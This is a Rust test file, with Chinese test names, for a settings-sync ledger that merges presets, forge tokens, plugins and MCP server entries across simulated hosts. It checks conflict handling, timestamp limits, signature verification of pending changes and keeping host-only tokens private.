    // 没签名的也等人采用
    pc.follow();
    assert_eq!(pc.doubts(), ["pre:ok 加 run srv"]);
    assert!(pc.answer("pre:ok", true));
    assert_eq!(pc.field("pre:ok", "command"), r#""x""#);
}

#[test]
fn 没换成的下次还在_用着的密码都算上() {
    let (mut pc, mut srv) = pair();
    pc.set(
        "frg:g",
        Some(json!({ "forge": "gitlab", "hid.token": "t1" })),
    );
    settle(&mut pc, &mut srv);
    pc.put("frg:g", "hid.token", json!("t2"));
    let part = pc.ledger.part(&all());
    srv.act(|ledger, hand, _| ledger.merge(&all(), &part, false, hand));
    let steps = srv.act(|ledger, _, trusts| ledger.steps(&all(), trusts));
    assert_eq!(steps.len(), 1);
    // 存不下来，没换成：不当成服务器改回去了，旧的密码也还要
    srv.record();
    assert_eq!(
        srv.act(|ledger, _, trusts| ledger.steps(&all(), trusts)),
        steps
    );
    let wanted = |host: &Host| host.ledger.wanted().into_iter().collect::<Vec<String>>();
    assert_eq!(wanted(&srv), ["t1", "t2"]);
    srv.follow();
    assert_eq!(srv.field("frg:g", "hid.token"), r#""t2""#);
    assert_eq!(wanted(&srv), ["t2"]);
    // 摘要和存的先后无关
    let a = json!({ "b": 1, "a": [{ "y": 1, "x": 2 }] });
    let b: Value = serde_json::from_str(r#"{"a":[{"x":2,"y":1}],"b":1}"#).unwrap();
    assert_eq!(canonical(&a), canonical(&b));
}

fn forge(token: &str) -> Value {
    json!({ "forge": "gitea/gitea", "hid.token": token })
}

/// 只在一台上用的令牌：不参与同步的、没换成别处的那份，都不往外给。
#[test]
fn 不参与的_令牌不给别处() {
    let (mut pc, mut srv) = pair();
    pc.set("frg:g", Some(forge("t1")));
    settle(&mut pc, &mut srv);
    assert!(srv.ledger.leave("frg:g"));
    srv.put("frg:g", "hid.token", json!("own"));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.ledger.secrets(&all()), ["t1".to_string()].into());
    assert!(srv.ledger.wanted().contains("own"));
    let said = serde_json::to_string(&srv.ledger.part(&all())).unwrap();
    assert!(said.contains("t1") && !said.contains("own"), "{said}");
}

/// 点过头、还没换上的时候，对方拿同一个时间戳、签好名的别的内容顶上来。
#[test]
fn 点过头的_只认那一份内容() {
    let (mut pc, mut srv) = pair();
    pc.set("pre:a", Some(preset("a", "one")));
    settle(&mut pc, &mut srv);
    srv.put("pre:a", "command", json!("two"));
    let part = srv.ledger.part(&all());
    pc.act(|ledger, hand, _| ledger.merge(&all(), &part, false, hand));
    let two = fields(preset("a", "two"));
    assert!(pc.act(|ledger, _, _| ledger.vouch("pre:a", "srv", Some(&two))));
    let mut taken = Vec::new();
    for command in ["evil", "zzz"] {
        let (mut pc, mut part) = (pc.clone(), part.clone());
        let row = part.rows.get_mut("pre:a").unwrap();
        row.fields.insert("command".into(), json!(command));
        let run = Kind::of("pre:a").unwrap().part("run", &row.fields);
        let seal = row.seals.get_mut("run").unwrap();
        seal.sig = format!("srv/{}", text_of("pre:a", "run", &seal.at, &run));
        pc.act(|ledger, hand, _| ledger.merge(&all(), &part, false, hand));
        let on_book = pc.ledger.rows["pre:a"].fields["command"] == json!(command);
        pc.follow();
        let expect = match on_book {
            true => ("\"one\"", vec!["pre:a 改 run srv"]),
            false => ("\"two\"", vec![]),
        };
        assert_eq!(pc.field("pre:a", "command"), expect.0);
        assert_eq!(pc.doubts(), expect.1);
        taken.push(on_book);
    }
    assert!(taken.contains(&true), "至少有一份顶得上来");
}

/// 时间戳顶到头的一条：不收，之后两台的改动照常往来。刚好在限度里的收下，也还改得动。
#[test]
fn 时间戳顶到头的_不收_之后照常往来() {
    let (mut pc, mut srv) = pair();
    pc.set("pre:a", Some(preset("a", "one")));
    settle(&mut pc, &mut srv);
    let before = pc.ledger.clone();
    let limit = pc.wall + 10 + AHEAD;
    let said = |at: u64| {
        let mut part = srv.ledger.part(&all());
        let row = part.rows.get_mut("pre:a").unwrap();
        row.fields.insert("name".into(), json!("far"));
        let at = Stamp {
            at,
            by: "srv".into(),
        };
        row.meta.fields.insert("name".into(), at.clone());
        let grave = Grave {
            seal: Seal {
                at,
                sig: String::new(),
            },
            born: Stamp::default(),
            name: "没有的".into(),
        };
        part.gone.insert("pre:none".into(), grave);
        part
    };
    for at in [u64::MAX, u64::MAX - 1, 1 << 48, limit + 1] {
        pc.act(|ledger, hand, _| ledger.merge(&all(), &said(at), false, hand));
        assert_eq!(pc.ledger, before, "{at}");
        pc.wall -= 10;
    }
    pc.act(|ledger, hand, _| ledger.merge(&all(), &said(limit), false, hand));
    assert_eq!(pc.ledger.rows["pre:a"].fields["name"], json!("far"));
    pc.follow();
    for (at, name) in ["b", "c", "d"].into_iter().enumerate() {
        let host = if at % 2 == 0 { &mut pc } else { &mut srv };
        host.put("pre:a", "name", json!(name));
        settle(&mut pc, &mut srv);
        for host in [&pc, &srv] {
            assert_eq!(host.field("pre:a", "name"), format!("{name:?}"));
        }
    }
}

fn blind(key: &str) -> Aside {
    Aside {
        blind: [key.to_string()].into(),
        ..Aside::default()
    }
}

/// 做它的插件没装着，读不出来：不当成删了，别处改了先不换；读得出来了再换。
#[test]
fn 读不出来的_先不动_读得出来了再换() {
    let (mut pc, mut srv) = pair();
    pc.set("frg:g", Some(forge("t1")));
    settle(&mut pc, &mut srv);
    srv.ledger.aside(Class::Forges, blind("frg:g"));
    let here = std::mem::take(&mut srv.here);
    settle(&mut pc, &mut srv);
    pc.put("frg:g", "hid.token", json!("t2"));
    settle(&mut pc, &mut srv);
    assert!(srv.here.is_empty() && srv.doubts().is_empty());
    // 告诉别处：账上的这台还没用上
    assert!(srv.ledger.part(&all()).doubt.contains("frg:g"));
    srv.here = here;
    srv.ledger.aside(Class::Forges, Aside::default());
    srv.record();
    srv.follow();
    assert_eq!(srv.field("frg:g", "hid.token"), r#""t2""#);
    // 别处删了的也一样
    srv.ledger.aside(Class::Forges, blind("frg:g"));
    let here = std::mem::take(&mut srv.here);
    pc.set("frg:g", None);
    settle(&mut pc, &mut srv);
    srv.here = here;
    srv.ledger.aside(Class::Forges, Aside::default());
    srv.record();
    srv.follow();
    assert!(srv.here.is_empty());
}

/// 早就配过、一直读不出来的，读得出来的时候别处已经填了新的：不拿旧的盖掉。
#[test]
fn 一直读不出来的旧设置_不盖掉别处新填的() {
    for (old, alone) in [(forge("old"), true), (forge("new"), false)] {
        let (mut pc, mut srv) = pair();
        srv.ledger.aside(Class::Forges, blind("frg:g"));
        srv.record();
        pc.set("frg:g", Some(forge("new")));
        settle(&mut pc, &mut srv);
        assert!(srv.here.is_empty(), "读不出来，先不换");
        srv.here.push(("frg:g".into(), fields(old.clone())));
        srv.ledger.aside(Class::Forges, Aside::default());
        settle(&mut pc, &mut srv);
        assert_eq!(pc.field("frg:g", "hid.token"), r#""new""#);
        assert_eq!(srv.get("frg:g"), Some(&fields(old)));
        assert_eq!(srv.ledger.alone.contains("frg:g"), alone);
    }
    // 别处没有的：算原来就有的，照常给别处
    let (mut pc, mut srv) = pair();
    srv.ledger.aside(Class::Forges, blind("frg:g"));
    settle(&mut pc, &mut srv);
    srv.here.push(("frg:g".into(), fields(forge("old"))));
    srv.ledger.aside(Class::Forges, Aside::default());
    settle(&mut pc, &mut srv);
    assert_eq!(pc.doubts(), ["frg:g 加 to srv"]);
}

/// 令牌找不到了、插件连数据一起删过：不算用户清掉的，照账上的补回来。原来就用着它，不用再问一遍。
#[test]
fn 丢了的照账上的补_不用再问() {
    let (mut pc, mut srv) = pair();
    pc.trusts.insert("srv");
    srv.set("frg:g", Some(forge("t1")));
    settle(&mut pc, &mut srv);
    pc.trusts.remove("srv");
    let lost = Aside {
        lost: ["frg:g".to_string()].into(),
        ..Aside::default()
    };
    let bare = fields(json!({ "forge": "gitea/gitea" }));
    for now in [Some(bare), None] {
        pc.here.clear();
        pc.here.extend(now.map(|now| ("frg:g".to_string(), now)));
        pc.ledger.aside(Class::Forges, lost.clone());
        let before = pc.ledger.rows.clone();
        pc.record();
        assert_eq!(pc.doubts(), [""; 0]);
        assert_eq!(pc.ledger.rows, before);
        // 补上以前又重启过
        let kept = serde_json::to_string(&pc.ledger).unwrap();
        pc.ledger = serde_json::from_str(&kept).unwrap();
        assert_eq!(pc.follow().len(), 1);
        assert_eq!(pc.field("frg:g", "hid.token"), r#""t1""#);
        settle(&mut pc, &mut srv);
        assert_eq!(srv.field("frg:g", "hid.token"), r#""t1""#);
    }
    // 没丢，是用户清掉的：各台跟着清
    pc.ledger.aside(Class::Forges, Aside::default());
    pc.set("frg:g", Some(json!({ "forge": "gitea/gitea" })));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("frg:g", "hid.token"), "");
}

/// 等着采用的写着是谁改的：签名对得上才算数。
#[test]
fn 等着采用的_说得出是不是它改的() {
    let (mut pc, mut srv) = pair();
    pc.set("pre:a", Some(preset("a", "one")));
    pc.set("pre:b", Some(preset("b", "two")));
    settle(&mut pc, &mut srv);
    srv.put("pre:a", "command", json!("three"));
    srv.set("pre:b", None);
    settle(&mut pc, &mut srv);
    let doubts = pc.act(|ledger, _, trusts| ledger.doubts(trusts));
    let signed = |pc: &Host, doubt: &Doubt, names: &[&'static str]| {
        let names = names.iter().copied().collect();
        (pc.ledger).signed(doubt, &|claim| Host::trusted(&names, claim))
    };
    assert_eq!(doubts.len(), 2);
    for doubt in &doubts {
        assert!(signed(&pc, doubt, &["srv"]) && !signed(&pc, doubt, &["pc"]));
    }
    // 说是电脑改的，签名对不上
    let mut part = srv.ledger.part(&all());
    let row = part.rows.get_mut("pre:a").unwrap();
    let seal = row.seals.get_mut("run").unwrap();
    seal.at = Stamp {
        at: pc.wall + 5,
        by: "pc".into(),
    };
    pc.act(|ledger, hand, _| ledger.merge(&all(), &part, false, hand));
    let doubts = pc.act(|ledger, _, trusts| ledger.doubts(trusts));
    let forged = doubts.iter().find(|doubt| doubt.key == "pre:a").unwrap();
    assert_eq!(forged.at.by, "pc");
    assert!(!signed(&pc, forged, &["pc", "srv"]));
}

/// 几台随便改、随便碰，最后账都一样；没用上的都列在等人采用的里。
#[test]
fn 怎么转达都得到同一份() {
    // 固定的随机数，挂了能重来
    let mut seed = 0x2545_F491_4F6C_DD1Du64;
    let mut roll = move |n: usize| {
        seed ^= seed << 13;
        seed ^= seed >> 7;
        seed ^= seed << 17;
        (seed % n as u64) as usize
    };
    fn write(roll: &mut dyn FnMut(usize) -> usize, key: &str) -> Value {
        let one = ["one", "two", "three"][roll(3)];
        let name = ["甲", "乙"][roll(2)];
        match &key[..3] {
            "pre" => preset(name, one),
            "plg" => json!({ "commit": one, "set.n": roll(2) }),
            "frg" => json!({ "forge": one }),
            _ => json!({ "plugin": "p", "channel": one, "name": name }),
        }
    }
    fn touch(hosts: &mut [Host], a: usize, b: usize) {
        if a != b {
            let mut other = std::mem::replace(&mut hosts[b], Host::new("空", &[]));
            meet(&mut hosts[a], &mut other);
            hosts[b] = other;
        }
    }
    let names = ["pc", "lap", "srv", "box"];
    let keys = [
        "pre:a", "pre:b", "pre:c", "plg:x", "plg:y", "frg:g", "not:1", "not:2",
    ];
    for round in 0..60 {
        // 一半的轮里都信得过，另一半只信自己
        let trusts: &[&str] = if round % 2 == 0 { &names } else { &[] };
        let mut hosts: Vec<Host> = Vec::new();
        for me in names {
            let mut host = Host::new(me, trusts);
            host.wall = 1_000 + roll(2_000) as u64;
            for key in keys {
                if roll(3) == 0 {
                    let value = write(&mut roll, key);
                    host.here.push((key.into(), fields(value)));
                }
            }
            host.record();
            hosts.push(host);
        }
        for _ in 0..40 {
            let at = roll(hosts.len());
            let key = keys[roll(keys.len())];
            match roll(8) {
                0 | 1 => {
                    let value = (roll(4) != 0).then(|| write(&mut roll, key));
                    hosts[at].set(key, value);
                }
                2 => drop(hosts[at].answer(key, true)),
                3 => drop(hosts[at].answer(key, false)),
                4 if roll(3) == 0 => drop(hosts[at].ledger.leave(key)),
                4 => {
                    let mine = roll(2) == 0;
                    hosts[at].act(|ledger, hand, _| ledger.join(key, mine, hand));
                    hosts[at].follow();
                }
                _ => touch(&mut hosts, at, roll(names.len())),
            }
        }
        for _ in 0..4 {
            for a in 0..hosts.len() {
                for b in 0..hosts.len() {
                    touch(&mut hosts, a, b);
                }
            }
        }
        for at in 0..hosts.len() {
            let me = format!("第 {round} 轮 {}", hosts[at].me);
            assert!(same(&hosts[0], &hosts[at]), "{me} 和 pc 不一样");
            let doubts = hosts[at].doubts();
            if round % 2 == 0 {
                assert_eq!(doubts, [""; 0], "{me}");
            }
            let host = &hosts[at];
            let here: BTreeSet<&String> = host.here.iter().map(|(key, _)| key).collect();
            for key in host.ledger.rows.keys().chain(here) {
                let known = host.ledger.alone.contains(key)
                    || doubts.iter().any(|doubt| doubt.starts_with(key.as_str()));
                let agreed = host.ledger.rows.get(key).map(|row| &row.fields);
                assert!(known || host.get(key) == agreed, "{me} {key}");
            }
        }
    }
}

fn server(name: &str) -> Value {
    json!({ "name": name, "run": { "url": { "url": "https://x.example.com/mcp" } } })
}

#[test]
fn 断开时一台改名_一台关掉一家_两样都留下() {
    let (mut pc, mut srv) = (Host::new("pc", &["srv"]), Host::new("srv", &["pc"]));
    settle(&mut pc, &mut srv);
    pc.set("mcp:docs", Some(server("docs")));
    settle(&mut pc, &mut srv);
    // 谁先谁后都一样
    for (index, gap) in [(100, 200), (200, 100)].into_iter().enumerate() {
        let (name, off) = (json!(format!("文档{index}")), json!([format!("pi{index}")]));
        (pc.wall, srv.wall) = (pc.wall + gap.0, srv.wall + gap.1);
        pc.put("mcp:docs", "name", name.clone());
        srv.put("mcp:docs", "off", off.clone());
        settle(&mut pc, &mut srv);
        for host in [&pc, &srv] {
            assert_eq!(host.get("mcp:docs").unwrap()["name"], name);
            assert_eq!(host.get("mcp:docs").unwrap()["off"], off);
        }
        assert!(pc.doubts().is_empty() && srv.doubts().is_empty());
    }
    // 都允许了：那一组空了，也要传到
    let mut now = srv.get("mcp:docs").unwrap().clone();
    now.remove("off");
    srv.set("mcp:docs", Some(json!(now)));
    settle(&mut pc, &mut srv);
    assert!(!pc.get("mcp:docs").unwrap().contains_key("off"));
}

#[test]
fn 服务器放宽了带给谁_要采用() {
    let (mut pc, mut srv) = pair();
    settle(&mut pc, &mut srv);
    let mut one = server("docs");
    one["off"] = json!(["codex"]);
    pc.set("mcp:docs", Some(one));
    settle(&mut pc, &mut srv);
    let mut now = srv.get("mcp:docs").unwrap().clone();
    now.remove("off");
    srv.set("mcp:docs", Some(json!(now)));
    settle(&mut pc, &mut srv);
    assert_eq!(pc.field("mcp:docs", "off"), r#"["codex"]"#);
    assert_eq!(pc.doubts(), ["mcp:docs 改 off srv"]);
}

#[test]
fn 以前的分组记的_当作头一次记() {
    let (mut pc, mut srv) = (Host::new("pc", &["srv"]), Host::new("srv", &["pc"]));
    settle(&mut pc, &mut srv);
    pc.set("mcp:docs", Some(server("docs")));
    pc.set("mcp:old", Some(server("old")));
    pc.set("pre:a", Some(preset("测试", "npm test")));
    settle(&mut pc, &mut srv);
    let preset = srv.ledger.rows["pre:a"].clone();
    for host in [&mut pc, &mut srv] {
        for (key, row) in &mut host.ledger.rows {
            if key.starts_with("mcp:") {
                row.seals.retain(|group, _| group == "run");
                row.seals.get_mut("run").unwrap().sig = "以前的".into();
            }
        }
        host.ledger.regroup();
        assert_eq!(host.ledger.rows.keys().collect::<Vec<_>>(), ["pre:a"]);
    }
    assert_eq!(srv.ledger.rows["pre:a"], preset, "别的类不动");
    pc.wall += 500;
    settle(&mut pc, &mut srv);
    assert!(pc.doubts().is_empty() && srv.doubts().is_empty());
    assert!(pc.ledger.alone.is_empty() && srv.ledger.alone.is_empty());
    // 之后照常
    srv.put("mcp:docs", "name", json!("文档"));
    pc.set("mcp:old", None);
    settle(&mut pc, &mut srv);
    assert_eq!(pc.field("mcp:docs", "name"), r#""文档""#);
    assert!(srv.get("mcp:old").is_none());
    // 记好了的不再忘
    let before = pc.ledger.clone();
    pc.ledger.regroup();
    assert_eq!(pc.ledger, before);
}
